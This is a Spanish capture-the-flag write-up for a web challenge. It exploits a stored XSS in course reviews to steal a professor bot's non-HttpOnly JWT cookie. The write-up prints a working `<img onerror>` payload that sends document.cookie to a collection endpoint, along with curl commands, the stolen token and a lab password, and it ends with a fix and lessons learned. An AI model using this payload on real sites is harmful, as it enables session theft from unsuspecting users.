# EduLab — La reseña del profesor

- **Categoría:** Web (Media) — 100 pts
- **Autor:** spiedra
- **Instancia:** http://chals.tropicalhunters.com:9015
- **Flag:** `TH{stored_xss_c0ntexto_del_profesor}`

## Enunciado (verbatim)

> Publica una reseña que robe la cookie del profesor y la envíe al panel de
> monitoreo del campus (/api/collect). Luego léela en /exfil y decodifica el
> token: el premio viaja dentro de la sesión del profesor.

## Vulnerabilidad

**Stored XSS + robo de cookie hacia un endpoint de exfiltración.**

La app tiene dos piezas que encajan:

1. **Stored XSS en las reseñas.** El formulario de reseña de cada curso hace
   `POST /api/courses/<slug>/comments` con `{"body": "..."}` y la lista se
   renderiza en el cliente con `dangerouslySetInnerHTML: {__html: e.body}`.
   El HTML se guarda **crudo** y se devuelve **crudo**: no hay sanitización
   ni cabecera CSP. Cualquier `<img onerror=...>` ejecuta en el navegador de
   quien lea el curso.
2. **El panel de monitoreo `/api/collect` está pensado para recibir datos.**
   `GET /api/collect?data=...` guarda el parámetro en el bucket del
   `edulab_sid` emisor, y `/exfil` lo lista con `GET /api/collect/list`.
   Es el sumidero legítimo que el enunciado manda a usar.

El robo de cookie es clásico: `document.cookie` solo expone lo que **no** es
HttpOnly. Aquí `edulab_sid` sí es HttpOnly, pero `edulab_token` (el JWT que
lleva la flag del profesor) **no** lo es.

## Explotación

### 1. Sesión y bucket propios

```sh
curl -c jar -X POST http://chals.tropicalhunters.com:9015/api/auth/login \
  -H 'content-type: application/json' \
  -d '{"username":"ana","password":"VPJPW5HAYuAUP8uf"}'
```

El login (y cualquier `GET /api/*`) asigna `edulab_sid` con `HttpOnly`. Ese sid
define **mi bucket**: todo lo que publique o exfilitre con esa cookie se lee
desde mi sesión.

### 2. Publicar la reseña con el payload

```json
{
  "body": "<img src=x onerror=\"document.cookie='edulab_sid=<MI-SID>; path=/';fetch('/api/collect?data='+encodeURIComponent(document.cookie))\">"
}
```

- `dangerouslySetInnerHTML` usa `innerHTML`, así que `<script>` **no** corre:
  hay que usar un sink de evento (`onerror` de `<img>`).
- El `fetch` a `/api/collect?data=` deja el cookie robado **en mi bucket**.
- Se publica enviando `edulab_token` **y** `edulab_sid` en el mismo request: si
  falta el sid, el servidor inventa un bucket nuevo en el `Set-Cookie` y el
  comentario cae donde no lo puedo leer.

```sh
curl -b "edulab_token=$TOKEN" -b "edulab_sid=$MYSID" \
  -H 'content-type: application/json' \
  -d @payload.json \
  http://chals.tropicalhunters.com:9015/api/courses/meteorologia-101/comments
```

### 3. Esperar la visita del profesor

El profesor (o su bot) abre la reseña, el `onerror` dispara y el `edulab_token`
del profesor llega a `/api/collect`. Se lee desde `/exfil` (o directo con la
API), con **mi** sid + token:

```sh
curl -b "edulab_token=$TOKEN" -b "edulab_sid=$MYSID" \
  http://chals.tropicalhunters.com:9015/api/collect/list
```

Respuesta observada:

```json
{"collected":[
  {"at":1796318775687,"data":"edulab_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiI1MDAxIiwidXNlcm5hbWUiOiJwcm9mZXNvciIsInVzZXJfbGV2ZWwiOiJwcm9mZXNvciIsImZsYWciOiJUSHtzdG9yZWRfeHNzX2MwbnRleHRvX2RlbF9wcm9mZXNvcn0ifQ.aiAlkfFhC59cWifMLebG152fc1WUYWk9Cx6xZpnug3c"}
]}
```

### 4. Decodificar el JWT

El payload del token robado (base64url, sin verificar firma) es:

```json
{
  "sub": "5001",
  "username": "profesor",
  "user_level": "profesor",
  "flag": "TH{stored_xss_c0ntexto_del_profesor}"
}
```

**Flag: `TH{stored_xss_c0ntexto_del_profesor}`**

## Detalles que costaron

- **Matriz de visibilidad.** `POST comments` exige `edulab_token`; `GET
  comments` exige token **y** el mismo `edulab_sid` que creó el comentario.
  Sin sid el servidor asigna uno nuevo (HttpOnly) y el comentario queda en un
  bucket huérfano. Con dos `edulab_sid` en el mismo header gana el último.
- **`/admin` no es la vista del profesor**: devuelve 403 embebido en el
  cliente, y no hay endpoint admin de lectura total en el frontend.
- **`<script>` no funciona** con `innerHTML`; el sink tiene que ser de evento.
- **El token del profesor no tiene `exp`**: la "caducidad" que se nota viene
  del reinicio de la instancia, no del JWT.

## Causa raíz

El servidor almacena y devuelve el cuerpo de la reseña sin sanitizar, y el
cliente lo inserta como HTML:

```js
// roto — HTML del usuario confiado y renderizado como marcado
<div dangerouslySetInnerHTML={{ __html: comment.body }} />
```

Corregido:

```js
// 1) sanitizar al guardar (allowlist de etiquetas), y/o
// 2) renderizar como texto
<div>{comment.body}</div>

// además: cabecera CSP que limite scripts a origen propio
Content-Security-Policy: default-src 'self'; script-src 'self'
```

Aprendizajes clave:

1. **`dangerouslySetInnerHTML` es literalmente "peligrosamente"**: cualquier
   string que venga de un usuario es HTML ejecutable.
2. **XSS + cookie no-HttpOnly = robo de sesión.** Marca HttpOnly en las
   cookies de sesión; aquí el sid lo estaba y el token no.
3. **Un endpoint de exfiltración legítimo** (`/api/collect`) baja muchísimo la
   fricción del atacante: no hace falta infraestructura propia, el propio
   campus recibe los datos.
4. **Sanitizar al guardar es mejor que sanitizar al mostrar**: si el dato ya
   es seguro en reposo, ningún consumidor olvidado lo vuelve a exponer.

## Reproducción

```sh
python3 edulab-03-la-resena-del-profesor/solve.py
```

El script inicia sesión, publica la reseña con el payload, espera la visita
del profesor, lee `/api/collect/list` y decodifica el JWT hasta imprimir la
flag.

> Instancia compartida, se reinicia cada ~30 minutos: vacía comentarios y
> registros de `/api/collect`. Tras cada reinicio hay que reloguearse,
> recuperar `edulab_sid` y republicar el payload.
